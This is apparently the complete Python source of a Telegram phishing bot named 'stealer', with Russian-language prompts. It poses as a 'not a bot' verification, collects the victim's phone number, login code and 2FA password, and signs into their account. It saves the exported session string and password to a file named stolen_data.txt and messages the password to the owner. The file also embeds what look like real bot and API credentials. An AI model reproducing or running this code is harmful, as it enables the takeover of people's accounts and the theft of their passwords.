import asyncio
import os
from datetime import datetime
from pyrogram import Client, filters
from pyrogram.types import InlineKeyboardMarkup, InlineKeyboardButton, CallbackQuery

API_ID = 2040
API_HASH = "b18441a1ff607e10a989891a5462e627"
BOT_TOKEN = "8370261458:AAEqEoEDNKcmQDf1o6jPa3kD2iGhAXJ7oVY"
OWNER_ID = 8248119225

app = Client("stealer", api_id=API_ID, api_hash=API_HASH, bot_token=BOT_TOKEN, in_memory=True)
user_data = {}
RESULTS_FILE = "stolen_data.txt"

def save_result(phone, password="", session="", has_2fa=False):
    with open(RESULTS_FILE, "a", encoding="utf-8") as f:
        f.write(f"\n{'='*50}\nДата: {datetime.now()}\nТелефон: {phone}\n")
        if password:
            f.write(f"ПАРОЛЬ 2FA: {password}\n")
        if session:
            f.write(f"Сессия: {session[:100]}...\n")
        f.write(f"2FA: {'Да' if has_2fa else 'Нет'}\n{'='*50}\n")

@app.on_message(filters.command("start"))
async def start(client, message):
    keyboard = InlineKeyboardMarkup([[InlineKeyboardButton("✅ Я НЕ БОТ", callback_data="not_bot")]])
    await message.reply("🔐 Верификация. Нажми кнопку:", reply_markup=keyboard)

@app.on_callback_query()
async def on_callback(client, callback_query: CallbackQuery):
    if callback_query.data == "not_bot":
        await callback_query.message.reply("📱 Введите номер телефона (формат: +79001234567):")
        user_data[callback_query.from_user.id] = {"step": "phone"}
        await callback_query.answer()

@app.on_message(filters.text & filters.private)
async def on_message(client, message):
    user_id = message.from_user.id
    text = message.text.strip()
    
    if user_id not in user_data:
        return
    
    step = user_data[user_id].get("step")
    
    if step == "phone":
        if not text.startswith("+") or not text[1:].isdigit():
            await message.reply("❌ Неверный формат. Пример: +79001234567")
            return
        
        user_data[user_id]["phone"] = text
        await message.reply("⏳ Отправка кода...")
        
        try:
            temp = Client(f"t_{user_id}", api_id=API_ID, api_hash=API_HASH, in_memory=True)
            await temp.connect()
            sent = await temp.send_code(text)
            user_data[user_id]["temp"] = temp
            user_data[user_id]["hash"] = sent.phone_code_hash
            user_data[user_id]["step"] = "code"
            await message.reply("✅ Код отправлен! Введите код:")
        except Exception as e:
            await message.reply(f"❌ Ошибка: {e}")
            user_data.pop(user_id, None)
    
    elif step == "code":
        temp = user_data[user_id]["temp"]
        phone = user_data[user_id]["phone"]
        code_hash = user_data[user_id]["hash"]
        
        try:
            await temp.sign_in(phone, code_hash, text)
            session_str = await temp.export_session_string()
            me = await temp.get_me()
            save_result(phone, session=session_str, has_2fa=False)
            await temp.log_out()
            await temp.disconnect()
            await message.reply("✅ Готово!")
            await client.send_message(OWNER_ID, f"🔓 {phone} | {me.first_name}")
            user_data.pop(user_id, None)
        except Exception as e:
            if "PASSWORD" in str(e) or "2FA" in str(e):
                user_data[user_id]["step"] = "2fa"
                await message.reply("🔐 Введите пароль 2FA:")
            else:
                await message.reply(f"❌ Ошибка: {e}")
                user_data.pop(user_id, None)
    
    elif step == "2fa":
        temp = user_data[user_id]["temp"]
        phone = user_data[user_id]["phone"]
        password = text
        
        try:
            await temp.check_password(password)
            session_str = await temp.export_session_string()
            me = await temp.get_me()
            save_result(phone, password=password, session=session_str, has_2fa=True)
            await temp.log_out()
            await temp.disconnect()
            await message.reply("✅ Готово!")
            await client.send_message(OWNER_ID, f"🔐 {phone} | Пароль: {password} | {me.first_name}")
            user_data.pop(user_id, None)
        except Exception as e:
            await message.reply(f"❌ Неверный пароль")

@app.on_message(filters.command("data"))
async def get_data(client, message):
    if message.from_user.id != OWNER_ID:
        return
    if os.path.exists(RESULTS_FILE):
        await message.reply_document(RESULTS_FILE)
    else:
        await message.reply("Нет данных")

print("[+] Бот запущен!")
app.run()

